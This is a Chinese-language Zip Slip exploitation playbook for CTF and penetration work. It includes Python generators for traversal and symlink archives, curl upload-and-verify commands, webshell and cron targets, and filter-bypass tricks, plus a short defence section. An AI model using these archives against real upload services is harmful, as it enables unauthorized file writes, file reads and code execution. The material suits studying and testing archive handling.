---
title: Zip Slip（压缩包路径穿越）实战手册
categories: ["web"]
topics: ["压缩包路径穿越", "符号链接条目", "解压接口利用", "语言库校验差异"]
signals: ["zip slip", "extractall", "ZipArchiveEntry", "../", "unzip"]
load_when: "目标提供压缩包上传/导入/恢复/主题安装等解压功能，需要构造穿越条目写入任意路径时"
---

# Zip Slip（压缩包路径穿越）实战手册

> **适用版本**：与具体语言/库相关，不存在单一版本边界。Java `java.util.zip`、Apache Commons Compress、Go `archive/zip`、Node 的 `yauzl` 等默认把条目名当路径拼接，不做校验；Python `zipfile` 会剥离 `..` 与绝对路径，但 `tarfile.extractall` 在旧版本默认 `fully_trusted`；.NET 与 PHP 的校验行为随版本演进。判断依据永远是“目标实际调用的是哪个解压 API”。
> **最后更新**：2026-12-05
> **覆盖**：穿越条目构造、符号链接与硬链接、与上传接口结合、各语言库差异、检测与利用
> **参考**：Snyk Zip Slip 研究、Python tarfile 提取过滤器文档、CWE-22、evilarc（详见文末）

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：接口接受 `.zip`/`.tar`/`.tar.gz`/`.jar`/`.war` 并返回“解压成功”“导入完成”“已恢复备份”“主题已安装”等提示；或者上传单个文件后服务端自动打包再解包（常见于批量导入、头像包、插件市场）。

5 分钟命令清单：

```bash
TARGET=https://target.example.com

# 1. 找入口：上传/导入/恢复/插件/主题
curl -s "$TARGET/" | grep -oiE '(action|href)="[^"]*(upload|import|restore|theme|plugin)[^"]*"'

# 2. 用正常包探路，看回显是否泄露解压路径与文件名
zip -r ok.zip ok.txt >/dev/null
curl -s -F 'file=@ok.zip' "$TARGET/api/upload"
curl -s -F 'file=@ok.zip;type=application/zip' "$TARGET/api/import"

# 3. 造一个最朴素的穿越包（写 ../ 层级）
python3 - <<'EOF'
import zipfile
with zipfile.ZipFile('evil.zip','w') as z:
    z.writestr('../../../../tmp/zipslip_probe.txt', 'pwned')
EOF
unzip -l evil.zip          # 本地确认条目名原样保留

# 4. 上传后确认是否落地
curl -s -F 'file=@evil.zip' "$TARGET/api/upload"
curl -s -o /dev/null -w '%{http_code}\n' "$TARGET/tmp/zipslip_probe.txt"

# 5. 若是 tar 系，先看是否接受 tar 与是否解符号链接
tar -tvf normal.tar.gz
```

| 现象 | 推断 |
| --- | --- |
| 上传后返回解压目录或文件列表 | 服务端确实解包，且可能把条目名回显（便于确认是否原样） |
| 提示“文件类型不允许”但 zip 魔数 `PK\x03\x04` 被接受 | 只校验扩展名/MIME，压缩包本身可过 |
| 上传后页面出现压缩包内的文件名 | 解压结果被索引/列表展示，写文件后可访问 |
| 只接受图片但接口有 `unzip` 参数 | 存在“上传图片包后解压”的隐式流程 |
| 报错含 `FileNotFoundException: .../../` | 路径拼接未做规范化，穿越很可能成立 |
| 只允许 `.tar.gz` | 可尝试符号链接/硬链接条目，利用面比 zip 更宽 |
| 解压到临时目录后再整体 `mv` | 仍可按最终落点计算 `../` 深度，或利用二次触发 |

## 核心知识点

### 条目名就是路径：三种穿越写法

多数解压实现直接 `new File(destDir, entry.getName())`，条目名里的 `..` 不会被解释为“上一级”，而是原样交给文件系统：

```text
../../../../var/www/html/shell.jsp
..\..\..\..\inetpub\wwwroot\shell.aspx
/var/www/html/shell.jsp          # 绝对路径，部分库会直接采信
C:\inetpub\wwwroot\shell.aspx    # Windows 盘符
\\attacker\share\payload.dll     # UNC，写网络路径
```

要点：`..` 的层数必须按**解压进程的当前工作目录**计算，而不是你上传时看到的路径；不确定时从 1 层到 8 层各写一份，命中即落地。

### 符号链接与硬链接条目

zip 可以用外部属性标记条目为符号链接（Unix mode `S_IFLNK`），tar 原生支持 `SYMTYPE`/`LNKTYPE`：

```text
# tar 中的符号链接条目
link -> /etc/passwd
# tar 中的硬链接条目
hardlink -> ../../etc/shadow
```

利用方式：

- 先写一个指向敏感文件的软链，再让应用通过“预览/下载/校验”接口读取该路径，等于任意文件读取。
- 软链指向 webroot 下可执行脚本，再写内容进去（部分解压器会跟随软链）。
- 硬链接在解压后可让两个路径共享 inode，配合“删除原文件但保留副本”的逻辑绕过清理。

注意：不同解压器对软链的处理差异极大——`unzip` CLI 会创建软链，Python `zipfile` 不会，Go 标准库不会；tar 系几乎都会。判断依据是目标用什么解。

### 各语言/库的校验差异

| 语言/库 | 默认行为 | 备注 |
| --- | --- | --- |
| Java `java.util.zip.ZipInputStream`/`ZipFile` | 不校验 | `ZipEntry.getName()` 原样返回，需自行 `getCanonicalPath` 前缀判断 |
| Apache Commons Compress | 不校验 | `ZipArchiveEntry.getName()` 原样；提供 `getCanonicalName()` 但不会自动用 |
| Python `zipfile.extract/extractall` | 剥离 `..` 与绝对路径 | 相对安全，但 `writestr` 构造的包在别处解压仍危险 |
| Python `tarfile.extractall` | 旧版默认 `fully_trusted` | 3.12 起提供 `filter=` 参数，未显式指定仍可能不安全 |
| Node `yauzl` | 不校验 | 只给 `entry.fileName`，路径拼接由调用方负责 |
| Node `adm-zip` | 旧版本不校验 | 新版有部分规范化，需按实际版本测 |
| Node `unzipper`/`tar-fs` | 视版本 | 历史上多次修补，升级不代表业务代码安全 |
| Go `archive/zip` | 不校验 | `filepath.Join(dst, f.Name)` 后必须 `strings.HasPrefix` 校验 |
| PHP `ZipArchive::extractTo` | 版本相关 | 旧版对 `../` 处理不严，以目标实测为准 |
| .NET `ZipFile.ExtractToDirectory` | 新版本校验并抛异常 | 旧 .NET Framework 需注意；`ZipArchive` 手动解压仍不校验 |
| Ruby `rubyzip` | 历史版本未校验 | 后续版本修复，但业务自写 `File.join` 仍可能穿越 |

结论：**不要按语言下结论，要按“实际调用的 API + 版本 + 是否自行校验”下结论**。CTF 中若给出源码，直接搜 `extract`、`unzip`、`ZipEntry`、`tarfile`、`ZipArchive`。

### 与上传接口结合的攻击面

穿越写文件的价值取决于落点：

| 落点 | 效果 |
| --- | --- |
| webroot 下的 `shell.jsp`/`shell.php`/`shell.aspx` | 直接 RCE |
| `.env`、`config.php`、`application.yml`、`web.config` | 覆盖配置，二次 RCE 或泄露凭据 |
| `~/.ssh/authorized_keys` | 免密登录（需目标用户目录可写） |
| `/etc/cron.d/`、`/var/spool/cron/` | 定时任务执行 |
| `WEB-INF/web.xml`、`classes/*.class` | 容器级利用（需重启/重载） |
| 日志文件 | 写入恶意内容，配合日志解析/反序列化 |
| 应用模板/主题目录 | 模板注入（SSTI） |
| `.bashrc`、`profile.d` | 下次登录执行 |

典型链路：**上传 zip → 穿越写入 webroot → 访问 webshell**。若目标把上传目录映射到静态资源路径，也可先写“看似无害”的 `.html`/`.svg` 验证落点，再换脚本后缀。

### 校验绕过

- **扩展名黑名单 vs 条目名**：只检查压缩包内条目后缀时，用 `shell.jsp.`、`shell.jsp::$DATA`（Windows）、大小写混写、`.jspx`、`.phtml` 绕过。
- **只检查前 N 个条目**：把恶意条目放在最后，或放在 `__MACOSX/` 之后。
- **只防 `../` 不防绝对路径**：直接写 `/var/www/html/x`。
- **只做字符串替换**：把 `../` 替换为空串的实现，可用 `....//`、`..%2f`（部分框架会二次解码）、`..\/` 绕过。
- **路径规范化顺序错误**：先校验后拼接、或先拼接后 `replace`，都会留下 `..`。
- **双重压缩**：zip 内再套 zip，二次解压逻辑遗漏校验。
- **大小写与 Unicode**：Windows 不区分大小写，`..\`、`..／`（全角）在特定实现下等价。

### 检测与验证

- 本地：`unzip -l evil.zip` 看条目名是否保留 `../`；`zipinfo -v` 看 external attributes 判断是否为软链。
- 远端：上传后访问推测路径；若无法访问，用“解压后列表”接口确认文件名，或用错误信息里的绝对路径推断深度。
- 盲测技巧：写一个同名但内容不同的文件覆盖已知静态资源（如 `favicon.ico`），观察是否变化——可确认穿越方向与深度。

## 攻击链与解题流程

### Step 1 定位解压入口

**目的**：找到“上传 + 解压”这一对动作，以及解压后的落点。
**命令**：抓包看上传接口的响应；对返回的路径做目录探测；读前端 JS 找 `import`/`restore` 调用。
**前提**：有可用上传功能（有时需登录）。
**失败分支**：只上传不解压 → 找另一个触发点（“开始导入”“应用主题”“恢复备份”按钮）；或上传后由定时任务解压，需等待。

### Step 2 构造穿越包

**目的**：让条目名在解压后落到目标目录。
**命令**：

```bash
python3 - <<'EOF'
import zipfile
depth = 5
name = "../" * depth + "var/www/html/shell.jsp"
payload = '<%@ page import="java.util.*" %><% out.println("ok"); %>'
with zipfile.ZipFile("evil.zip", "w", zipfile.ZIP_DEFLATED) as z:
    z.writestr("readme.txt", "hello")          # 正常条目，降低可疑度
    z.writestr(name, payload)
EOF
unzip -l evil.zip
```

**前提**：知道或能猜测解压工作目录与 webroot 的相对关系。
**失败分支**：条目被规范化（Python zipfile 解包）→ 换 tar 或换软链；服务端只接受特定后缀 → 改条目名后缀/加白名单扩展。

### Step 3 投递并触发

**目的**：让服务端真正执行解压。
**命令**：`curl -s -F 'file=@evil.zip;filename=theme.zip' "$TARGET/api/theme/install"`。
**前提**：绕过上传的类型/大小限制（改 MIME、加 zip 魔数、分卷）。
**失败分支**：返回“解压失败”但文件已部分写出 → 检查是否先写后校验；返回 403 → 换接口/换参数名/换 multipart 边界。

### Step 4 验证落点并升级

**目的**：确认写入成功，并把“能写”升级为“能执行”。
**命令**：访问 `https://target/shell.jsp`；若被静态过滤，改用 `.jspx`、`.phtml`、`.cer`；若目录不可执行，改覆盖配置文件。
**前提**：落点目录可被 Web 访问或可被应用加载。
**失败分支**：写成功但 404 → 落点不在 webroot，改用“任意文件读取”类接口回读验证；写成功但无解析 → 覆盖已有可执行文件或配置文件。

### Step 5 清理与固化

**目的**：减少痕迹、保持可用。
**命令**：删除上传的压缩包（若接口支持）、恢复被覆盖文件的原内容、记录所有写入路径。
**前提**：有删除权限或能再次穿越覆盖。
**失败分支**：无法清理 → 至少记录清楚，交付报告时说明残留文件与影响。

## 常见变体与绕过

- **符号链接读取**：tar 条目 `link -> /etc/passwd` + 应用“预览解压结果”功能 = 任意文件读取，不需要写权限。
- **硬链接覆盖**：`LNKTYPE` 指向目标文件，随后写同名条目改变内容（部分解压器行为不同）。
- **Zip64 与长文件名**：超长路径可绕过按长度截断的校验；Zip64 扩展字段可让某些解析器误判条目名。
- **嵌套压缩**：外层 zip 只含一个内层 zip，服务端解两次；第一层骗过校验，第二层穿越。
- **`__MACOSX/` 与资源分支**：macOS 打包产生的元数据条目常被忽略，可用于藏 payload。
- **Windows 特有**：`..\`、盘符 `C:`、UNC 路径、`shell.aspx/` 目录条目后再写文件、`::$DATA` 附加数据流。
- **编码绕过**：UTF-8 flag 与 CP437 不一致导致条目名被不同解析器解读成不同路径；用非 ASCII 文件名混淆审计日志。
- **与解压后处理结合**：先写 `.properties`/`.yml` 触发配置重载，再写脚本；或写 `META-INF/services` 触发 SPI 加载（jar/war 场景）。
- **压缩炸弹**：与穿越组合时注意资源消耗，CTF 中可能只考“能否写出文件”。

## 工具与脚本模板

### 依赖与版本

| 组件 | 版本/前提 | 说明 |
| --- | --- | --- |
| Python 3 | 标准库 `zipfile`/`tarfile` | 构造穿越条目、软链条目最方便 |
| evilarc | Python 2 脚本 | 经典 Zip Slip 构造工具，支持 zip/tar |
| `unzip`/`zipinfo` | Info-ZIP | 本地验证条目名与 external attributes |
| `tar`/`bsdtar` | 系统自带 | 验证 `SYMTYPE`/`LNKTYPE` 条目 |
| zipdetails | Perl 脚本 | 查看 zip 结构细节（extra field、flag） |
| Burp Suite | 任意 | 改 multipart 文件名与 Content-Type |

模板一：构造 zip/tar 穿越包（Python3）

```python
#!/usr/bin/env python3
# 用法: python3 mkslip.py out.zip 5 var/www/html/shell.jsp payload.jsp
import io, sys, tarfile, zipfile

out, depth, target, src = sys.argv[1], int(sys.argv[2]), sys.argv[3], sys.argv[4]
name = "../" * depth + target
data = open(src, "rb").read()

if out.endswith(".tar") or out.endswith(".tar.gz"):
    mode = "w:gz" if out.endswith(".gz") else "w"
    with tarfile.open(out, mode) as t:
        ti = tarfile.TarInfo(name)
        ti.size = len(data)
        t.addfile(ti, io.BytesIO(data))
        # 软链条目：指向 /etc/passwd
        link = tarfile.TarInfo("../" * depth + "leak")
        link.type, link.linkname = tarfile.SYMTYPE, "/etc/passwd"
        t.addfile(link)
else:
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("readme.txt", "hello")
        z.writestr(name, data)
print("written:", out, "->", name)
```

模板二：上传与验证

```bash
# 上传（按实际接口调整字段名与 filename）
curl -s -F 'file=@evil.zip;filename=theme.zip;type=application/zip' \
     "$TARGET/api/theme/install"

# 验证条目是否原样保留
unzip -l evil.zip | sed -n '1,6p'
zipinfo -v evil.zip | grep -iE 'file name|external|unix'

# 访问落点
curl -s -o /dev/null -w '%{http_code}\n' "$TARGET/shell.jsp"
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 深度按上传目录算 | 文件写到意想不到的位置或失败 | 先写多层（1~8）各一份，看哪个命中；或用覆盖静态资源验证方向 |
| 用 Python `zipfile.extract` 本地验证 | 本地“没穿越”，误判漏洞不存在 | 本地用 `unzip`/`zipinfo` 看条目名，服务端可能用 Java/Go 解 |
| 忽略绝对路径 | 只测 `../` 没测 `/var/www/...` | 同时提交绝对路径条目，部分库直接采信 |
| 混淆 tar 与 zip 行为 | 软链条目在 zip 里没生效 | 确认目标解压器类型；软链优先用 tar |
| 上传被类型校验拦截 | 接口直接 400 | 改 `Content-Type`、改后缀、加 `PK\x03\x04` 头、分卷/嵌套 |
| 写入成功但访问 404 | 以为没写进去 | 用“解压列表/预览”接口确认；检查是否写到容器临时层 |
| 覆盖后未生效 | 缓存/需重载 | 覆盖配置后触发重载接口，或等进程重启 |
| 条目名被 URL 编码 | 文件名里出现 `%2e%2e` | zip 条目不做 URL 解码，别多此一举编码 |
| Windows 路径分隔符 | Linux 服务端把 `..\` 当普通文件名 | 按目标 OS 选分隔符；两者都试 |

## 进阶方向

- **解压后二次处理链**：写 `web.xml`/`beans.xml` 触发容器重载；写 `META-INF/services` 触发 SPI；写 `.properties` 触发配置热加载。
- **符号链接 + 任意文件读取**：不写文件也能读敏感文件，隐蔽性更高。
- **竞态利用**：解压与校验/移动之间存在 TOCTOU，先写临时目录再被移动。
- **容器环境**：写到挂载卷、`/proc/self/`、`/var/run/`；注意只读文件系统限制。
- **CTF 出题视角**：只校验压缩包外层后缀、只检查前 3 个条目、只防 `../` 不防绝对路径、允许 tar 软链、解压目录与 webroot 的相对深度需推算。
- **防御视角**：解压前对每个条目做 `getCanonicalPath` 前缀校验、拒绝绝对路径与 `..`、禁用软链/硬链、限制解压大小与条目数、解压到隔离目录后再按白名单移动。
- **检测规则**：上传包内条目名含 `..`、含绝对路径、含软链类型；解压后文件出现在预期目录之外。

## 参考来源

1. Snyk: Zip Slip Vulnerability — https://snyk.io/research/zip-slip-vulnerability（访问于 2026-12-05）
2. CWE-22: Path Traversal — https://cwe.mitre.org/data/definitions/22.html（访问于 2026-12-05）
3. Python `tarfile` 提取过滤器文档 — https://docs.python.org/3/library/tarfile.html#extraction-filters（访问于 2026-12-05）
4. Python `zipfile` 文档 — https://docs.python.org/3/library/zipfile.html（访问于 2026-12-05）
5. Apache Commons Compress 安全公告 — https://commons.apache.org/proper/commons-compress/security.html（访问于 2026-12-05）
6. evilarc — https://github.com/ptoomey3/evilarc（访问于 2026-12-05）
7. OWASP: Path Traversal — https://owasp.org/www-community/attacks/Path_Traversal（访问于 2026-12-05）
8. Go `archive/zip` 文档 — https://pkg.go.dev/archive/zip（访问于 2026-12-05）
9. Info-ZIP `unzip` 手册 — https://linux.die.net/man/1/unzip（访问于 2026-12-05）
